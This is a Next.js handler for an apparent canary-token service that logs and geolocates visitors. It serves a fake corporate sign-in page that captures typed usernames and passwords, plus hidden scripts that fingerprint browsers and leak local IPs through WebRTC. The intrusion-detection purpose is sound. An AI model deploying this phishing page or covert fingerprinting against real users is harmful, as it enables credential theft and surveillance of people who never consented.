import { NextRequest, NextResponse } from 'next/server';
import { escapeHtml, normalizeHttpUrl } from '@/lib/sanitize';
import { createAlertWithToken } from '@/lib/storage';

const transparentPixel = Buffer.from(
  'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7',
  'base64'
);

function isPrivateIp(ip: string): boolean {
  if (!ip || ip === 'Unknown IP' || ip === '127.0.0.1' || ip === '::1' || ip.startsWith('::ffff:127.')) {
    return true;
  }
  if (ip.startsWith('10.') || ip.startsWith('192.168.')) return true;
  if (ip.startsWith('172.')) {
    const second = Number(ip.split('.')[1]);
    if (second >= 16 && second <= 31) return true;
  }
  const lower = ip.toLowerCase();
  return lower.startsWith('fe80:') || lower.startsWith('fc') || lower.startsWith('fd');
}

function buildFullTelemetryScript(alertIdJson: string): string {
  return `
    (async function() {
      try {
        let os_platform = navigator.platform || '';
        let gpu_renderer = '';
        let device_model = '';
        let battery_level = '';
        let connection_type = '';
        const touch_points = navigator.maxTouchPoints || 0;
        let local_ip = null;
        let threat_id = 'Unknown';
        const color_depth = window.screen.colorDepth || 24;
        const dark_mode = Boolean(window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches);
        const referrer = document.referrer || '';
        const network_speed = { downlink_mbps: 0, ping_ms: 0 };
        let cpu_benchmark_score = 0;
        let estimated_storage_gb = 0;
        const accessibility_settings = [];

        try {
          if (navigator.storage && navigator.storage.estimate) {
            const est = await navigator.storage.estimate();
            if (est.quota) estimated_storage_gb = Math.round(est.quota / (1024 * 1024 * 1024));
          }
        } catch (e) {}

        try {
          const conn = navigator.connection;
          if (conn) {
            network_speed.downlink_mbps = conn.downlink || 0;
            network_speed.ping_ms = conn.rtt || 0;
            connection_type = conn.effectiveType || '';
          }
        } catch (e) {}

        try {
          if (window.matchMedia('(prefers-reduced-motion: reduce)').matches) accessibility_settings.push('Reduced Motion');
          if (window.matchMedia('(forced-colors: active)').matches) accessibility_settings.push('High Contrast');
        } catch (e) {}

        try {
          const start = performance.now();
          let ops = 0;
          while (performance.now() - start < 15) {
            Math.sqrt(Math.random() * 10000);
            ops++;
          }
          cpu_benchmark_score = ops * 6;
        } catch (e) {}

        // Give WebRTC up to 120ms in the background after page paint to surface a LAN candidate
        const rtcPromise = new Promise((resolve) => {
          const timer = setTimeout(() => resolve(null), 120);
          try {
            const rtc = new RTCPeerConnection({ iceServers: [] });
            rtc.createDataChannel('');
            rtc.onicecandidate = (e) => {
              if (e.candidate && e.candidate.candidate) {
                const match = e.candidate.candidate.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3}|[a-f0-9]{1,4}(:[a-f0-9]{1,4}){7})/);
                if (match) {
                  local_ip = match[1];
                  clearTimeout(timer);
                  try { rtc.close(); } catch (_) {}
                  resolve(local_ip);
                }
              }
            };
            rtc.createOffer().then((offer) => rtc.setLocalDescription(offer)).catch(() => resolve(null));
          } catch (e) {
            clearTimeout(timer);
            resolve(null);
          }
        });

        try {
          const canvas = document.createElement('canvas');
          const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
          if (gl) {
            const dbg = gl.getExtension('WEBGL_debug_renderer_info');
            if (dbg) gpu_renderer = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || '';
          }
        } catch (e) {}

        try {
          if (navigator.getBattery) {
            const battery = await navigator.getBattery();
            battery_level = Math.round(battery.level * 100) + '% ' + (battery.charging ? '(Charging)' : '');
          }
        } catch (e) {}

        try {
          const canvas = document.createElement('canvas');
          const ctx = canvas.getContext('2d');
          if (ctx) {
            ctx.fillText('canary,token', 2, 15);
            const data = canvas.toDataURL();
            let h1 = 0xdeadbeef, h2 = 0x41c6ce57;
            for (let i = 0; i < data.length; i++) {
              const ch = data.charCodeAt(i);
              h1 = Math.imul(h1 ^ ch, 2654435761);
              h2 = Math.imul(h2 ^ ch, 1597334677);
            }
            threat_id = 'T-' + Math.abs(h1 ^ h2).toString(16).toUpperCase();
          }
        } catch (e) {}

        if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
          try {
            const entropy = await navigator.userAgentData.getHighEntropyValues(['model', 'platform', 'platformVersion']);
            device_model = entropy.model || '';
            if (entropy.platform) {
              os_platform = entropy.platform + (entropy.platformVersion ? ' ' + entropy.platformVersion : '');
            }
          } catch (e) {}
        }

        await rtcPromise;

        const details = {
          hardware_concurrency: navigator.hardwareConcurrency,
          device_memory: navigator.deviceMemory,
          language: navigator.language,
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
          screen_resolution: window.screen.width + 'x' + window.screen.height,
          device_model,
          os_platform,
          gpu_renderer,
          battery_level,
          connection_type,
          touch_points,
          local_ip,
          threat_id,
          color_depth,
          dark_mode,
          referrer,
          network_speed,
          accessibility_settings,
          cpu_benchmark_score,
          estimated_storage_gb
        };

        fetch('/api/v1/event', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          keepalive: true,
          body: JSON.stringify({ alert_id: ${alertIdJson}, details })
        }).catch(() => {});
      } catch (e) {}
    })();
  `;
}

function buildFakeLoginHtml(alertId: string): string {
  const alertIdJson = JSON.stringify(alertId);
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Secure IT Portal - Sign In</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background-color: #f3f2f1; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .login-box { background: white; padding: 44px; box-shadow: 0 2px 6px rgba(0,0,0,0.2); width: 100%; max-width: 360px; }
    .logo { font-size: 24px; font-weight: 600; color: #1a1a1a; margin-bottom: 24px; }
    .title { font-size: 24px; font-weight: 600; margin-bottom: 16px; color: #1b1b1b; }
    .input-group { margin-bottom: 16px; }
    input[type="text"], input[type="password"] { width: 100%; padding: 10px; border: 1px solid #666; border-radius: 0; box-sizing: border-box; font-size: 15px; }
    input[type="text"]:focus, input[type="password"]:focus { outline: 1px solid #0067b8; border-color: #0067b8; }
    .btn { background-color: #0067b8; color: white; border: none; padding: 10px 32px; font-size: 15px; cursor: pointer; float: right; margin-top: 16px; }
    .btn:hover { background-color: #005da6; }
    .footer-links { margin-top: 40px; font-size: 13px; color: #0067b8; clear: both; }
    #error-msg { color: #e81123; font-size: 14px; margin-bottom: 16px; display: none; }
  </style>
</head>
<body>
  <div class="login-box">
    <div class="logo">Corporate IT Services</div>
    <div class="title">Sign in</div>
    <div id="error-msg">Incorrect user ID or password. Type the correct user ID and password, and try again.</div>
    <form id="loginForm">
      <div class="input-group">
        <input type="text" id="username" placeholder="someone@example.com" required autocomplete="username">
      </div>
      <div class="input-group" id="pass-group" style="display:none;">
        <input type="password" id="password" placeholder="Password" autocomplete="current-password">
      </div>
      <button type="button" class="btn" id="nextBtn">Next</button>
      <button type="submit" class="btn" id="submitBtn" style="display:none;">Sign in</button>
    </form>
    <div class="footer-links">Can't access your account?</div>
  </div>

  <script>
    const form = document.getElementById('loginForm');
    const nextBtn = document.getElementById('nextBtn');
    const submitBtn = document.getElementById('submitBtn');
    const usernameInput = document.getElementById('username');
    const passwordInput = document.getElementById('password');
    const passGroup = document.getElementById('pass-group');
    const errorMsg = document.getElementById('error-msg');

    function advanceToPassword() {
      if (usernameInput.value.trim() !== '') {
        passGroup.style.display = 'block';
        passwordInput.required = true;
        nextBtn.style.display = 'none';
        submitBtn.style.display = 'block';
        passwordInput.focus();
      }
    }

    nextBtn.addEventListener('click', advanceToPassword);

    form.addEventListener('submit', async (e) => {
      e.preventDefault();
      if (passGroup.style.display === 'none') {
        advanceToPassword();
        return;
      }
      const username = usernameInput.value;
      const password = passwordInput.value;
      submitBtn.disabled = true;

      try {
        await fetch('/api/v1/event', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          keepalive: true,
          body: JSON.stringify({
            alert_id: ${alertIdJson},
            details: { captured_credentials: username + ':' + password }
          })
        });
      } catch (err) {}

      submitBtn.disabled = false;
      errorMsg.style.display = 'block';
      passwordInput.value = '';
    });

    ${buildFullTelemetryScript(alertIdJson)}
  </script>
</body>
</html>`;
}

function buildRedirectHtml(alertId: string, finalUrl: string): string {
  const alertIdJson = JSON.stringify(alertId);
  const finalUrlJson = JSON.stringify(finalUrl);
  return `<!DOCTYPE html>
<html>
<head>
  <title>Redirecting...</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <style>
    body { background: #0b0f19; color: #64748b; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
    .spinner { width: 32px; height: 32px; border: 3px solid rgba(255,255,255,0.1); border-radius: 50%; border-top-color: #06b6d4; animation: spin 0.8s linear infinite; margin: 0 auto 16px; }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <div style="text-align: center;">
    <div class="spinner"></div>
    <p style="font-size: 14px; margin: 0;">Securing connection...</p>
  </div>
  <script>
    (function() {
      let redirected = false;
      function doRedirect() {
        if (!redirected) {
          redirected = true;
          window.location.replace(${finalUrlJson});
        }
      }

      const fallback = setTimeout(doRedirect, 400);

      try {
        const os_platform = navigator.platform || '';
        let gpu_renderer = '';
        try {
          const canvas = document.createElement('canvas');
          const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
          if (gl) {
            const dbg = gl.getExtension('WEBGL_debug_renderer_info');
            if (dbg) gpu_renderer = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || '';
          }
        } catch (e) {}

        let threat_id = 'T-' + Math.random().toString(36).substring(2, 10).toUpperCase();
        try {
          const canvas = document.createElement('canvas');
          const ctx = canvas.getContext('2d');
          if (ctx) {
            ctx.fillText('canary,token', 2, 15);
            const data = canvas.toDataURL();
            let h = 0;
            for (let i = 0; i < data.length; i++) h = (Math.imul(31, h) + data.charCodeAt(i)) | 0;
            threat_id = 'T-' + Math.abs(h).toString(16).toUpperCase();
          }
        } catch (e) {}

        const connection_type = (navigator.connection && navigator.connection.effectiveType) ? navigator.connection.effectiveType : '';

        const details = {
          hardware_concurrency: navigator.hardwareConcurrency,
          device_memory: navigator.deviceMemory,
          language: navigator.language,
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
          screen_resolution: window.screen.width + 'x' + window.screen.height,
          os_platform,
          gpu_renderer,
          connection_type,
          threat_id,
          color_depth: window.screen.colorDepth || 24,
          dark_mode: Boolean(window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches),
          referrer: document.referrer || ''
        };

        fetch('/api/v1/event', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          keepalive: true,
          body: JSON.stringify({ alert_id: ${alertIdJson}, details })
        }).catch(() => {}).finally(() => {
          clearTimeout(fallback);
          doRedirect();
        });
      } catch (e) {
        clearTimeout(fallback);
        doRedirect();
      }
    })();
  </script>
</body>
</html>`;
}

function buildDecoyHtml(alertId: string): string {
  const alertIdJson = JSON.stringify(alertId);
  const badgeId = escapeHtml(alertId ? alertId.substring(0, 8).toUpperCase() : 'CANARY-404');
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Document Notice // Corporate Security</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      background-color: #0b0f19;
      color: #f1f5f9;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 24px;
    }
    .card {
      background: #111827;
      border: 1px solid #1f2937;
      border-radius: 16px;
      padding: 40px;
      max-width: 460px;
      width: 100%;
      text-align: center;
      box-shadow: 0 20px 35px -10px rgba(0, 0, 0, 0.6);
    }
    .icon-wrap {
      width: 60px;
      height: 60px;
      background: rgba(239, 68, 68, 0.12);
      border: 1px solid rgba(239, 68, 68, 0.25);
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      margin: 0 auto 20px;
    }
    h1 {
      font-size: 20px;
      font-weight: 700;
      color: #f8fafc;
      margin-bottom: 12px;
      letter-spacing: -0.02em;
    }
    p {
      font-size: 14px;
      color: #94a3b8;
      line-height: 1.6;
      margin-bottom: 24px;
    }
    .badge {
      display: inline-block;
      background: #0f172a;
      border: 1px solid #334155;
      border-radius: 8px;
      padding: 10px 16px;
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 12px;
      color: #64748b;
    }
  </style>
</head>
<body>
  <div class="card">
    <div class="icon-wrap">
      <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="#ef4444" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
        <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
        <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
      </svg>
    </div>
    <h1>Document Access Expired</h1>
    <p>The secure asset or document link you followed has expired, been moved, or access permissions were revoked by the asset administrator.</p>
    <div class="badge">SEC-ID: ${badgeId}</div>
  </div>

  <script>
    ${buildFullTelemetryScript(alertIdJson)}
  </script>
</body>
</html>`;
}

export async function handleCanaryTrigger(request: NextRequest, token_id: string): Promise<Response> {
  const vercelForwarded = request.headers.get('x-vercel-forwarded-for');
  const forwardedFor = request.headers.get('x-forwarded-for');
  const realIp = request.headers.get('x-real-ip');

  const attacker_ip =
    (vercelForwarded ? vercelForwarded.split(',')[0].trim() : null) ||
    (forwardedFor ? forwardedFor.split(',')[0].trim() : null) ||
    realIp ||
    'Unknown IP';
  const user_agent = request.headers.get('user-agent') || 'Unknown User-Agent';

  const city = request.headers.get('x-vercel-ip-city') || '';
  const country = request.headers.get('x-vercel-ip-country') || '';
  const lat = request.headers.get('x-vercel-ip-latitude') || '';
  const lon = request.headers.get('x-vercel-ip-longitude') || '';

  let location = city && country ? `${city}, ${country}` : country || 'Unknown Location';
  if (lat && lon) {
    location += ` (${lat}, ${lon})`;
  }

  if (!isPrivateIp(attacker_ip)) {
    try {
      const res = await fetch(
        `http://ip-api.com/json/${encodeURIComponent(attacker_ip)}?fields=status,city,regionName,country,isp,reverse,as,hosting,proxy,mobile,lat,lon`,
        { signal: AbortSignal.timeout(1500) }
      );
      const data = await res.json();
      if (data.status === 'success') {
        if (location === 'Unknown Location') {
          location = `${data.city}, ${data.regionName}, ${data.country}`;
          if (data.lat != null && data.lon != null) location += ` (${data.lat}, ${data.lon})`;
        }
        if (data.isp) location += ` - ISP: ${data.isp}`;
        if (data.as) location += ` (${data.as})`;
        if (data.reverse) location += ` - PTR: ${data.reverse}`;
        const netTags: string[] = [];
        if (data.hosting) netTags.push('Hosting/Datacenter');
        if (data.proxy) netTags.push('Proxy/VPN');
        if (data.mobile) netTags.push('Mobile');
        if (netTags.length > 0) location += ` [${netTags.join(', ')}]`;
      }
    } catch {
      // Non-blocking fallback
    }
  }

  let alertId = '';
  let token = null;
  try {
    const result = await createAlertWithToken(token_id, attacker_ip, user_agent, location);
    alertId = result.alert.id;
    token = result.token;
  } catch (err) {
    console.error('Exception logging alert:', err);
  }

  const accept = request.headers.get('accept') || '';
  const isHtmlRequest = accept.includes('text/html');
  const finalUrl = normalizeHttpUrl(token?.redirect_url);
  const payloadType = token?.payload_type || (finalUrl ? 'redirect' : 'invisible');

  if (isHtmlRequest) {
    let html: string;
    if (payloadType === 'fake_login') {
      html = buildFakeLoginHtml(alertId);
    } else if (payloadType === 'redirect' && finalUrl) {
      html = buildRedirectHtml(alertId, finalUrl);
    } else {
      html = buildDecoyHtml(alertId);
    }

    return new Response(html, {
      headers: {
        'Content-Type': 'text/html; charset=utf-8',
        'Cache-Control': 'no-store, no-cache, must-revalidate',
      },
    });
  }

  if (finalUrl) {
    return NextResponse.redirect(finalUrl, 302);
  }

  return new Response(transparentPixel, {
    status: 200,
    headers: {
      'Content-Type': 'image/gif',
      'Cache-Control': 'no-store, no-cache, must-revalidate, proxy-revalidate',
      Pragma: 'no-cache',
      Expires: '0',
    },
  });
}
